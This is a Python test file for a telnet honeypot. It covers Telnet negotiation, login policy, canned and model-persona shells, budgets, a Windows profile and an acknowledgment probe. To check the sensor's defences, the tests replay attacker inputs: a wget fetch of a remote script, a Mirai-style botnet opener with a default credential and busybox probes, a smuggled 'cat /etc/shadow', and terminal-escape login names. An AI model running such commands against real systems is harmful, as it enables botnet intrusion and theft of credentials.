"""Telnet trap tests: IAC handling, login policy, canned shell, persona path and budgets."""

from __future__ import annotations

import asyncio
from types import SimpleNamespace

import pytest

from agents import hooks, shell
from agents.budget import CANNED_INTERACTIVE, Budget, BudgetConfig
from listeners import telnet
from listeners.base import ListenerContext, ServiceSettings
from listeners.events import EventWriter
from scenarios.schema import LoginPolicy

IAC_JUNK = bytes([255, 251, 24, 255, 250, 24, 0, 120, 116, 101, 114, 109, 255, 240])


class FakeHistory:
    def __init__(self, replies: dict[str, str]) -> None:
        self.replies = replies
        self.calls: list[tuple[dict, dict]] = []

    async def ainvoke(self, input, config):
        self.calls.append((input, config))
        text = input["messages"][0].content
        return SimpleNamespace(content=self.replies.get(text, f"-bash: {text}: not found\n"))


@pytest.fixture(autouse=True)
def reset_hooks():
    hooks.reset()
    hooks.set_budget(Budget(BudgetConfig()))  # entry points always set one; fail closed otherwise
    yield
    hooks.reset()


@pytest.fixture
async def telnet_server():
    servers = []

    async def _start(persona=None, accept="after_n", persona_sessions=None, max_commands=None):
        writer = EventWriter(None)
        ctx = ListenerContext(writer, bind_host="127.0.0.1", seed="test", persona_history=persona,
                              persona_sessions=persona_sessions)
        if max_commands is not None:
            ctx.limits.max_commands_per_connection = max_commands
        settings = ServiceSettings(name="telnet", enabled=True, port=0,
                                   policy=LoginPolicy(accept=accept, after_n_min=2, after_n_max=2))
        ctx.settings["telnet"] = settings
        objs = await telnet.start(ctx, settings)
        servers.extend(objs)
        reader, w = await asyncio.open_connection("127.0.0.1", objs[0].sockets[0].getsockname()[1])
        return writer, reader, w

    yield _start
    for s in servers:
        s.close()


async def read_until(reader, marker: bytes, timeout: float = 3.0) -> bytes:
    # Stop exactly at the marker: bytes that arrive in the same segment (the next prompt
    # after "Login incorrect", say) must stay in the stream for the next call.
    try:
        return await asyncio.wait_for(reader.readuntil(marker), timeout)
    except asyncio.IncompleteReadError as exc:           # peer closed first
        return exc.partial


async def login(reader, w, user: bytes, password: bytes) -> bytes:
    await read_until(reader, b"login: ")
    w.write(IAC_JUNK + user + b"\r\n")
    out = await read_until(reader, b"Password: ")
    assert bytes([255, 251, 1]) in out                       # IAC WILL ECHO before password
    w.write(password + b"\r\0")
    return out


def events(writer, event):
    return [e for e in writer.events if e["event"] == event]


async def test_telnet_fail_then_login_canned_shell(telnet_server):
    writer, reader, w = await telnet_server()
    await login(reader, w, b"admin", b"admin")
    assert b"Login incorrect" in await read_until(reader, b"Login incorrect")
    await login(reader, w, b"root", b"12345")
    banner = await read_until(reader, b"root@srv01:~# ")
    assert b"Welcome to" in banner
    w.write(b"whoami\r\n")
    assert b"root\r\n" in await read_until(reader, b":~# ")
    w.write(b"uname -a\r\n")
    assert b"Linux srv01" in await read_until(reader, b":~# ")
    w.write(b"wget http://198.51.100.7/x.sh\r\n")
    assert b"Connecting to 198.51.100.7:80... failed: Network is unreachable.\r\n" in \
        await read_until(reader, b":~# ")
    w.write(b"exit\r\n")
    assert (await read_until(reader, b"__never__")).endswith(b"logout\r\n")
    attempts = events(writer, "auth_attempt")
    assert [(a["username"], a["password"], a["success"]) for a in attempts] == [
        ("admin", "admin", False), ("root", "12345", True)]
    inputs = [e["data"]["input"] for e in events(writer, "command")]
    assert inputs == ["whoami", "uname -a", "wget http://198.51.100.7/x.sh", "exit"]


async def test_telnet_three_failures_close(telnet_server):
    writer, reader, w = await telnet_server(accept="none")
    for i in range(3):
        await login(reader, w, b"u%d" % i, b"p")
    tail = await read_until(reader, b"__never__")
    assert tail.count(b"Login incorrect") >= 1
    assert len(events(writer, "auth_attempt")) == 3


async def test_telnet_persona_path(telnet_server):
    fake = FakeHistory({"": "Last login: Mon Mar  2 09:14:01 2026\nroot@db01:~# ",
                        "last": "root     pts/0        198.51.100.4     Mon Mar  2 09:14   still logged in\nroot@db01:~# ",
                        "logout": "YYY-END-OF-SESSION-YYY"})
    writer, reader, w = await telnet_server(persona=fake, accept="all")
    await login(reader, w, b"root", b"root")
    first = await read_until(reader, b"root@db01:~# ")
    assert b"Last login" in first and b"\r\n" in first
    w.write(b"last\r\n")
    assert b"still logged in" in await read_until(reader, b"root@db01:~# ")
    w.write(b"logout\r\n")
    assert await read_until(reader, b"__never__") == b""     # closed, nothing written
    texts = [c[0]["messages"][0].content for c in fake.calls]
    assert texts == ["", "last", "logout"]
    assert fake.calls[1][1]["configurable"]["session_id"].startswith("telnet-")
    assert fake.calls[1][0]["username"] == "root"
    cmds = events(writer, "command")
    assert cmds[0]["data"]["input"] == "last" and "pts/0" in cmds[0]["data"]["response"]
    assert cmds[0]["data"]["persona"] is True


async def test_telnet_persona_history_freed_on_close(telnet_server):
    store: dict = {}

    class StoringHistory(FakeHistory):
        async def ainvoke(self, input, config):
            store.setdefault(config["configurable"]["session_id"], []).append(input)
            return await super().ainvoke(input, config)

    fake = StoringHistory({"": "root@db01:~# ", "logout": "YYY-END-OF-SESSION-YYY"})
    writer, reader, w = await telnet_server(persona=fake, accept="all", persona_sessions=store)
    await login(reader, w, b"root", b"root")
    await read_until(reader, b"root@db01:~# ")
    assert len(store) == 1
    w.write(b"logout\r\n")
    assert await read_until(reader, b"__never__") == b""
    for _ in range(50):
        if not store:
            break
        await asyncio.sleep(0.02)
    assert store == {}


async def test_telnet_budget_exhausted_uses_canned_without_model(telnet_server):
    hooks._budget = Budget(BudgetConfig(max_tokens_per_day=0))
    fake = FakeHistory({})
    writer, reader, w = await telnet_server(persona=fake, accept="all")
    await login(reader, w, b"root", b"root")
    out = await read_until(reader, b"__never__")
    assert CANNED_INTERACTIVE.encode() in out
    assert fake.calls == []
    assert any(e["data"].get("reason") == "budget" for e in events(writer, "limit"))


def test_iac_reader_strips_negotiation_across_chunks():
    class FakeConn:
        ctx = SimpleNamespace(limits=SimpleNamespace(max_line_bytes=4096))

    r = telnet.TelnetReader(FakeConn())  # type: ignore[arg-type]
    data = b"ro" + bytes([255]) + bytes([253, 1]) + b"o" + bytes([255, 250, 31, 0, 80]) \
        + bytes([255, 240]) + b"tx\x7f\r\n" + bytes([255, 255]) + b"\n"
    for i in range(len(data)):
        r.feed(data[i:i + 1])
    assert r.lines == [b"root", b"\xff"]


def test_missing_persona_prompt_file_falls_back_to_the_static_shell(tmp_path, monkeypatch):
    """A bad [llm] prompt_file must not stop the listener process; telnet keeps its
    canned shell instead of the model persona."""
    from configparser import ConfigParser

    from listeners.__main__ import build_context

    monkeypatch.setenv("ANTHROPIC_API_KEY", "test-key-not-used")
    cp = ConfigParser()
    cp["honeypot"] = {"log_file": str(tmp_path / "events.jsonl")}
    cp["scenario"] = {"seed": "0" * 64}
    cp["llm"] = {"llm_provider": "anthropic", "model_name": "m", "system_prompt": "s",
                 "prompt_file": str(tmp_path / "missing-prompt.txt")}
    cp["listeners"] = {"bind_host": "127.0.0.1", "quarantine_dir": str(tmp_path / "q"),
                       "llm": "true", "telnet_enabled": "true"}

    ctx = build_context(cp, tmp_path, None, data_dir=str(tmp_path / "data"))

    assert getattr(ctx, "persona_history", None) is None


async def test_telnet_iot_botnet_opener_gets_what_it_expects(telnet_server):
    """A real Mirai-style opener: enable, system, shell, sh, then a busybox applet probe."""
    writer, reader, w = await telnet_server(accept="all")
    await login(reader, w, b"root", b"vizxv")
    await read_until(reader, b"root@srv01:~# ")
    replies = []
    for line in (b"enable", b"system", b"shell", b"sh", b"/bin/busybox ECCHI",
                 b"cat /proc/cpuinfo | grep name | wc -l"):
        w.write(line + b"\r\n")
        replies.append(await read_until(reader, b"root@srv01:~# "))
    # enable is bash's builtin list (the bot reads nothing from it); bash knows neither
    # system nor shell, and sh starts a nested shell
    assert replies[0].startswith(b"enable .\r\nenable :\r\n")
    assert replies[0].endswith(b"enable wait\r\nroot@srv01:~# ")
    assert replies[1:4] == [b"-bash: system: command not found\r\nroot@srv01:~# ",
                            b"-bash: shell: command not found\r\nroot@srv01:~# ",
                            b"root@srv01:~# "]
    assert replies[4] == b"ECCHI: applet not found\r\nroot@srv01:~# "
    cpus = shell.host_for(None, "test").hardware.cpus   # the sensor's own VM shape
    assert replies[5] == f"{cpus}\r\nroot@srv01:~# ".encode()
    cmds = events(writer, "command")
    assert [c["data"]["input"] for c in cmds][:2] == ["enable", "system"]
    assert cmds[4]["data"]["response"].startswith("ECCHI: applet not found")


async def test_telnet_nul_bytes_from_a_bot_are_dropped_from_lines(telnet_server):
    """A loader that sends its C string terminators: the name, the password and each
    command arrive without them, so the applet probe gets its answer."""
    writer, reader, w = await telnet_server(accept="all")
    await login(reader, w, b"root\x00", b"vizxv\x00")
    await read_until(reader, b"root@srv01:~# ")
    w.write(b"sh\x00\r\n")
    assert await read_until(reader, b"root@srv01:~# ") == b"root@srv01:~# "
    w.write(b"/bin/busybox UNSTABLE\x00\r\n")
    assert await read_until(reader, b"root@srv01:~# ") == \
        b"UNSTABLE: applet not found\r\nroot@srv01:~# "
    w.write(b"\x00/bin/busybox ECCHI\r\x00")
    assert await read_until(reader, b"root@srv01:~# ") == \
        b"ECCHI: applet not found\r\nroot@srv01:~# "
    assert events(writer, "auth_attempt")[0]["username"] == "root"
    assert [c["data"]["input"] for c in events(writer, "command")] == [
        "sh", "/bin/busybox UNSTABLE", "/bin/busybox ECCHI"]


async def test_telnet_persona_answers_host_facts_without_the_model(telnet_server):
    fake = FakeHistory({"": "root@srv01:~# ", "logout": "YYY-END-OF-SESSION-YYY"})
    writer, reader, w = await telnet_server(persona=fake, accept="all")
    await login(reader, w, b"root", b"root")
    await read_until(reader, b"root@srv01:~# ")
    w.write(b"lspci | grep VGA -c\r\n")
    assert await read_until(reader, b"root@srv01:~# ") == b"1\r\nroot@srv01:~# "
    w.write(b"logout\r\n")
    assert await read_until(reader, b"__never__") == b""
    assert [c[0]["messages"][0].content for c in fake.calls] == ["", "logout"]


async def test_telnet_persona_reply_is_cut_to_one_round(telnet_server, tmp_path):
    fake = FakeHistory({"": "Last login: Mon Mar  2 09:14:01 2026\nroot@db01:~# ",
                        "systemctl is-active nginx":
                            "inactive\nroot@db01:~# cat /etc/shadow\nroot:$6$x::\n"
                            "root@db01:~# ",
                        "logout": "YYY-END-OF-SESSION-YYY"})
    writer, reader, w = await telnet_server(persona=fake, accept="all")
    await login(reader, w, b"root", b"root")
    await read_until(reader, b"root@db01:~# ")
    w.write(b"systemctl is-active nginx\r\n")
    out = await read_until(reader, b"root@db01:~# ")
    assert b"inactive" in out
    w.write(b"logout\r\n")
    rest = await read_until(reader, b"__never__")
    assert b"shadow" not in out + rest
    (notice,) = events(writer, "notice")
    assert notice["message"] == "Reply cut"
    assert notice["data"]["cut_reason"] == "next_command"
    assert notice["data"]["dropped_chars"] > 0
    assert notice["task_name"].startswith("telnet-")
    cmds = events(writer, "command")
    assert [c["data"]["input"] for c in cmds] == ["systemctl is-active nginx", "logout"]
    assert "shadow" not in cmds[0]["data"]["response"]

    # triage reads only what the client typed
    import json

    from agents.sessions import parse_log

    log = tmp_path / "events.jsonl"
    log.write_text("".join(json.dumps(e) + "\n" for e in writer.events))
    parsed = parse_log(log)
    commands = [c for camp in parsed.campaigns.values() for c in camp.commands]
    assert commands == ["systemctl is-active nginx", "logout"]


# ---- Windows Server profile: Microsoft Telnet Server and cmd.exe -----------------------------

async def test_telnet_on_windows_profile_is_microsoft_telnet_with_cmd_exe():
    from tests.os_helpers import _ctx, _scenario, _start, _talk

    scen = _scenario("windows-server-2022")
    servers, port = await _start(_ctx(scen), "telnet", scen)
    try:
        text = await _talk(port, [b"Administrator\r\n", b"pw\r\n", b"ver\r\n", b"uname -a\r\n",
                                  b"cd C:\\inetpub\\wwwroot\r\n", b"dir\r\n", b"exit\r\n"])
    finally:
        for s in servers:
            s.close()
    assert "Welcome to Microsoft Telnet Service\r\n" in text
    assert "login: " in text and "password: " in text
    assert "Microsoft Telnet Server.\r\n" in text
    assert "C:\\Users\\Administrator>" in text
    assert "Microsoft Windows [Version 10.0.20348.2849]" in text
    assert "'uname' is not recognized as an internal or external command," in text
    assert "C:\\inetpub\\wwwroot>" in text and " Directory of C:\\inetpub\\wwwroot" in text
    for word in ("login incorrect", "$ ", "# ", "/home/", "Linux"):
        assert word not in text


async def test_telnet_windows_exit_is_logged():
    from tests.os_helpers import _ctx, _scenario, _start, _talk

    scen = _scenario("windows-server-2022")
    ctx = _ctx(scen)
    servers, port = await _start(ctx, "telnet", scen)
    try:
        await _talk(port, [b"Administrator\r\n", b"pw\r\n", b"ver\r\n", b"exit\r\n"])
    finally:
        for s in servers:
            s.close()
    inputs = [e["data"]["input"].strip() for e in ctx.writer.events
              if e["event"] == "command" and e["message"] == "Telnet input"]
    assert inputs == ["ver", "exit"]


async def test_telnet_windows_login_name_cannot_put_escapes_in_the_prompt():
    from tests.os_helpers import _ctx, _scenario, _start, _talk

    scen = _scenario("windows-server-2022")
    servers, port = await _start(_ctx(scen), "telnet", scen)
    name = b"\x1b]0;owned\x07\x1b[2J" + b"A" * 300
    try:
        text = await _talk(port, [name + b"\r\n", b"pw\r\n", b"cd\r\n", b"exit\r\n"])
    finally:
        for s in servers:
            s.close()
    after = text.split("Microsoft Telnet Server.", 1)[1]
    assert "\x1b" not in after and "\x07" not in after
    prompts = [line for line in after.splitlines() if line.endswith(">")]
    assert prompts and all(len(p) <= 60 for p in prompts)
    assert "C:\\Users\\" in prompts[0]


# ---- acknowledge probe ([ack_probe], agents.ackprobe) ------------------------------------

ACK_SEED = "telnet-ack-seed"


def ack_on(**keys):
    from agents import ackprobe

    hooks.set_ack(ackprobe.Settings(enabled=True, **keys), ACK_SEED)
    return ackprobe.number_for(ACK_SEED, "127.0.0.1", ackprobe.utc_day())


def ack_events(writer, step=None):
    return [e for e in writer.events if e["event"] == "notice"
            and e["data"].get("ack_step") and (step is None or e["data"]["ack_step"] == step)]


async def raw_login(reader, w, user=b"root", password=b"root"):
    """A login from a client that never answers Telnet negotiation (a raw socket)."""
    await read_until(reader, b"login: ")
    w.write(user + b"\r\n")
    await read_until(reader, b"Password: ")
    w.write(password + b"\r\n")


async def test_telnet_ack_probe_off_changes_nothing(telnet_server):
    writer, reader, w = await telnet_server(accept="all")
    await raw_login(reader, w)
    await read_until(reader, b"root@srv01:~# ")
    w.write(b"whoami\r\n")
    out = await read_until(reader, b":~# ")
    assert out == b"root\r\nroot@srv01:~# "
    assert ack_events(writer) == []


async def test_telnet_ack_probe_raw_client_sees_the_note_and_acknowledges(telnet_server):
    number = ack_on()
    writer, reader, w = await telnet_server(accept="all")
    await raw_login(reader, w)
    await read_until(reader, b"root@srv01:~# ")
    w.write(b"whoami\r\n")
    out = await read_until(reader, b":~# ")
    note = f"ack-session: session {number} not acknowledged; run: ack-session {number}"
    assert out == f"root\r\n{note}\r\nroot@srv01:~# ".encode()
    w.write(b"uname -a\r\n")
    assert note.encode() in await read_until(reader, b":~# ")
    w.write(f"ack-session {number}\r\n".encode())
    assert await read_until(reader, b":~# ") == \
        f"session {number} acknowledged\r\nroot@srv01:~# ".encode()
    w.write(b"whoami\r\n")
    assert await read_until(reader, b":~# ") == b"root\r\nroot@srv01:~# "
    w.write(b"exit\r\n")
    await read_until(reader, b"__never__")
    (judgment,) = ack_events(writer, "judgment")
    assert judgment["data"]["ack_judgment"] == "sent"
    assert judgment["data"]["ack_terminal"] is False
    assert [e["data"]["ack_reply"] for e in ack_events(writer, "note")] == [1, 2]
    (reaction,) = ack_events(writer, "reaction")
    assert reaction["data"]["ack_reaction"] == "strict"
    assert reaction["data"]["ack_command"] == 3 and reaction["data"]["ack_notes"] == 2
    assert ack_events(writer, "no_reaction") == []
    assert [e["data"]["input"] for e in events(writer, "command")][2] == f"ack-session {number}"
    for _ in range(40):
        if ack_events(writer, "close"):
            break
        await asyncio.sleep(0.05)
    (close,) = ack_events(writer, "close")
    assert {k: close["data"][k] for k in ("ack_arm", "ack_judgment", "ack_commands",
                                          "ack_notes", "ack_reaction", "ack_connection")} == {
        "ack_arm": "probe", "ack_judgment": "sent", "ack_commands": 5, "ack_notes": 2,
        "ack_reaction": "strict", "ack_connection": 1}
    assert {e["data"]["ack_arm"] for e in ack_events(writer)} == {"probe"}


async def test_telnet_ack_probe_control_arm_is_judged_and_logged_without_the_note(
        telnet_server):
    ack_on(share=0)
    writer, reader, w = await telnet_server(accept="all")
    await raw_login(reader, w)
    await read_until(reader, b"root@srv01:~# ")
    w.write(b"whoami\r\n")
    assert await read_until(reader, b":~# ") == b"root\r\nroot@srv01:~# "
    w.write(b"uname -a\r\n")
    assert b"not acknowledged" not in await read_until(reader, b":~# ")
    w.write(b"ack-session 1\r\n")                       # not this source's number
    await read_until(reader, b":~# ")
    w.write(b"exit\r\n")
    await read_until(reader, b"__never__")
    for _ in range(40):
        if ack_events(writer, "close"):
            break
        await asyncio.sleep(0.05)
    (judgment,) = ack_events(writer, "judgment")
    assert judgment["data"]["ack_arm"] == "control"
    assert judgment["data"]["ack_judgment"] == "sent" and judgment["data"]["ack_note"] is False
    (reaction,) = ack_events(writer, "reaction")
    assert reaction["data"]["ack_reaction"] == "stale"
    assert reaction["data"]["ack_arm"] == "control"
    # Only its own stale command was answered with the note line, and that is counted.
    (note,) = ack_events(writer, "note")
    assert note["data"]["ack_arm"] == "control" and note["data"]["ack_reply"] == 3
    assert ack_events(writer, "no_reaction") == []
    (close,) = ack_events(writer, "close")
    assert {k: close["data"][k] for k in ("ack_arm", "ack_judgment", "ack_commands",
                                          "ack_notes", "ack_reaction")} == {
        "ack_arm": "control", "ack_judgment": "sent", "ack_commands": 4, "ack_notes": 1,
        "ack_reaction": "stale"}


async def test_telnet_ack_probe_line_mode_client_is_unknown_and_held(telnet_server):
    ack_on()
    writer, reader, w = await telnet_server(accept="all")
    await login(reader, w, b"root", b"root")             # answers negotiation
    await read_until(reader, b"root@srv01:~# ")
    w.write(b"whoami\r\n")
    out = await read_until(reader, b":~# ")
    (judgment,) = ack_events(writer, "judgment")
    assert judgment["data"]["ack_judgment"] == "unknown", str(judgment["data"])
    assert out == b"root\r\nroot@srv01:~# "
    assert judgment["data"]["ack_terminal"] is True and judgment["data"]["ack_chunks"] == 1


async def test_telnet_ack_probe_unknown_show_gives_the_note(telnet_server):
    number = ack_on(unknown="show")
    writer, reader, w = await telnet_server(accept="all")
    await login(reader, w, b"root", b"root")
    await read_until(reader, b"root@srv01:~# ")
    w.write(b"whoami\r\n")
    assert f"session {number} not acknowledged".encode() in await read_until(reader, b":~# ")


async def test_telnet_ack_probe_character_mode_typing_is_typed(telnet_server):
    ack_on(unknown="show")
    writer, reader, w = await telnet_server(accept="all")
    await login(reader, w, b"root", b"root")
    await read_until(reader, b"root@srv01:~# ")
    for key in b"whoami\r":
        w.write(bytes([key]))
        await w.drain()
        await asyncio.sleep(0.06)
    w.write(b"\n")
    assert await read_until(reader, b":~# ") == b"root\r\nroot@srv01:~# "
    (judgment,) = ack_events(writer, "judgment")
    assert judgment["data"]["ack_judgment"] == "typed"
    assert judgment["data"]["ack_keys"] == 6 and judgment["data"]["ack_chunks"] == 7


async def test_telnet_ack_probe_lines_ahead_of_the_prompt_are_sent(telnet_server):
    number = ack_on()
    writer, reader, w = await telnet_server(accept="all")
    await login(reader, w, b"root", b"root")
    w.write(b"whoami\r\nuname -a\r\n")                   # both before the first prompt
    await read_until(reader, b"root@srv01:~# ")
    out = await read_until(reader, b":~# ")
    assert f"session {number} not acknowledged".encode() in out
    (judgment,) = ack_events(writer, "judgment")
    assert judgment["data"]["ack_judgment"] == "sent"


async def test_telnet_ack_probe_persona_path_places_the_note_before_the_prompt(telnet_server):
    number = ack_on()
    fake = FakeHistory({"": "Last login: Mon Mar  2 09:14:01 2026\nroot@db01:~# ",
                        "last": "root     pts/0\nroot@db01:~# "})
    writer, reader, w = await telnet_server(persona=fake, accept="all")
    await raw_login(reader, w)
    await read_until(reader, b"root@db01:~# ")
    w.write(b"last\r\n")
    out = await read_until(reader, b"root@db01:~# ")
    note = f"ack-session: session {number} not acknowledged; run: ack-session {number}"
    assert out == f"root     pts/0\r\n{note}\r\nroot@db01:~# ".encode()
    w.write(f"bash -lc 'ack-session {number}'\r\n".encode())
    assert f"session {number} acknowledged".encode() in await read_until(reader, b"db01:~# ")
    w.write(b"ack-session 1\r\n")
    assert note.encode() in await read_until(reader, b"db01:~# ")
    texts = [c[0]["messages"][0].content for c in fake.calls]
    assert texts == ["", "last"]                         # the acknowledge lines never reach it
    reactions = [e["data"]["ack_reaction"] for e in ack_events(writer, "reaction")]
    assert reactions == ["loose", "stale"]
    w.close()
    for _ in range(40):
        if any(e["event"] == "close" for e in writer.events):
            break
        await asyncio.sleep(0.05)


async def test_telnet_ack_probe_no_reaction_is_logged_at_close(telnet_server):
    ack_on()
    writer, reader, w = await telnet_server(accept="all")
    await raw_login(reader, w)
    await read_until(reader, b"root@srv01:~# ")
    w.write(b"whoami\r\n")
    await read_until(reader, b":~# ")
    w.write(b"exit\r\n")
    await read_until(reader, b"__never__")
    for _ in range(40):
        if ack_events(writer, "no_reaction"):
            break
        await asyncio.sleep(0.05)
    (none,) = ack_events(writer, "no_reaction")
    assert none["data"]["ack_commands"] == 2 and none["data"]["ack_notes"] == 1


async def test_telnet_ack_probe_skips_windows_profiles():
    from tests.os_helpers import _ctx, _scenario, _start, _talk

    ack_on()
    scen = _scenario("windows-server-2022")
    ctx = _ctx(scen)
    servers, port = await _start(ctx, "telnet", scen)
    try:
        text = await _talk(port, [b"Administrator\r\n", b"pw\r\n", b"ver\r\n", b"exit\r\n"])
    finally:
        for s in servers:
            s.close()
    assert "acknowledged" not in text
    assert ack_events(ctx.writer) == []


async def test_telnet_ack_probe_canned_shell_stops_at_the_listener_command_limit(telnet_server):
    number = ack_on()
    # The login name counts as the connection's first command: three leaves two lines.
    writer, reader, w = await telnet_server(accept="all", max_commands=3)
    await raw_login(reader, w)
    await read_until(reader, b"root@srv01:~# ")
    for _ in range(2):
        w.write(f"ack-session {number}\r\n".encode())
        await read_until(reader, b":~# ")
    w.write(b"ack-session\r\n")
    assert await read_until(reader, b"__never__") == b""   # closed, no reply
    assert any(e["data"].get("reason") == "max_commands_per_connection"
               for e in events(writer, "limit"))
    assert len(ack_events(writer, "reaction")) == 2        # one per admitted line
    for _ in range(40):
        if ack_events(writer, "close"):
            break
        await asyncio.sleep(0.05)
    assert ack_events(writer, "close")[0]["data"]["ack_commands"] == 2


@pytest.mark.parametrize("line", ["ack-session", "ack-session 1"])
async def test_telnet_ack_probe_persona_path_stops_at_the_budget_command_cap(telnet_server,
                                                                             line):
    hooks.set_budget(Budget(BudgetConfig(max_commands_per_session=2)))
    ack_on()
    fake = FakeHistory({"": "Last login: Mon Mar  2 09:14:01 2026\nroot@db01:~# "})
    writer, reader, w = await telnet_server(persona=fake, accept="all")
    await raw_login(reader, w)
    await read_until(reader, b"root@db01:~# ")
    for _ in range(2):
        w.write(line.encode() + b"\r\n")
        await read_until(reader, b"db01:~# ")
    w.write(line.encode() + b"\r\n")
    rest = await read_until(reader, b"__never__")
    assert CANNED_INTERACTIVE.encode() in rest
    assert [c[0]["messages"][0].content for c in fake.calls] == [""]
    steps = [e["data"].get("step") for e in events(writer, "command")]
    assert steps == ["ack", "ack", "budget"]
    assert len(ack_events(writer, "reaction")) == (2 if line != "ack-session" else 0)


async def test_telnet_ack_probe_canned_bare_command_counts_one_note(telnet_server):
    number = ack_on()
    writer, reader, w = await telnet_server(accept="all")
    await raw_login(reader, w)
    await read_until(reader, b"root@srv01:~# ")
    w.write(b"ack-session\r\n")
    out = await read_until(reader, b":~# ")
    note = f"ack-session: session {number} not acknowledged; run: ack-session {number}"
    assert out == f"{note}\r\nroot@srv01:~# ".encode()   # one line, no second copy
    w.write(b"exit\r\n")
    await read_until(reader, b"__never__")
    for _ in range(40):
        if ack_events(writer, "close"):
            break
        await asyncio.sleep(0.05)
    (shown,) = ack_events(writer, "note")
    assert shown["data"]["ack_reply"] == 1 and shown["data"]["ack_notes"] == 1
    (none,) = ack_events(writer, "no_reaction")
    assert none["data"]["ack_notes"] == 1
    (close,) = ack_events(writer, "close")
    assert close["data"]["ack_notes"] == 1 and close["data"]["ack_reaction"] == "none"


async def test_telnet_ack_probe_judgment_keeps_whole_millisecond_gaps_through_the_log(
        telnet_server):
    from agents import normevent

    ack_on(unknown="show")
    writer, reader, w = await telnet_server(accept="all")
    await login(reader, w, b"root", b"root")
    await read_until(reader, b"root@srv01:~# ")
    for key in b"whoami\r":
        w.write(bytes([key]))
        await w.drain()
        await asyncio.sleep(0.04)
    w.write(b"\n")
    await read_until(reader, b":~# ")
    w.write(b"exit\r\n")
    await read_until(reader, b"__never__")
    for _ in range(40):
        if ack_events(writer, "close"):
            break
        await asyncio.sleep(0.05)
    (judgment,) = ack_events(writer, "judgment")
    data = judgment["data"]
    assert type(data["ack_gap_min_ms"]) is int and type(data["ack_gap_median_ms"]) is int
    assert data["ack_terminal"] is True and data["ack_note"] is False
    ev = normevent.normalize(judgment)
    assert ev["ack_step"] == "judgment" and ev["ack_judgment"] == "typed"
    assert type(ev["ack_gap_min_ms"]) is int and type(ev["ack_gap_median_ms"]) is int
    assert ev["ack_gap_median_ms"] >= 25
    assert ev["ack_terminal"] is True and ev["ack_note"] is False
    assert ev["ack_arm"] == "probe" and ev["ack_keys"] == 6
    (close,) = ack_events(writer, "close")
    closed = normevent.normalize(close)
    assert closed["ack_reaction"] == "none" and closed["ack_notes"] == 0
    assert closed["ack_commands"] == 2 and closed["ack_connection"] == 1
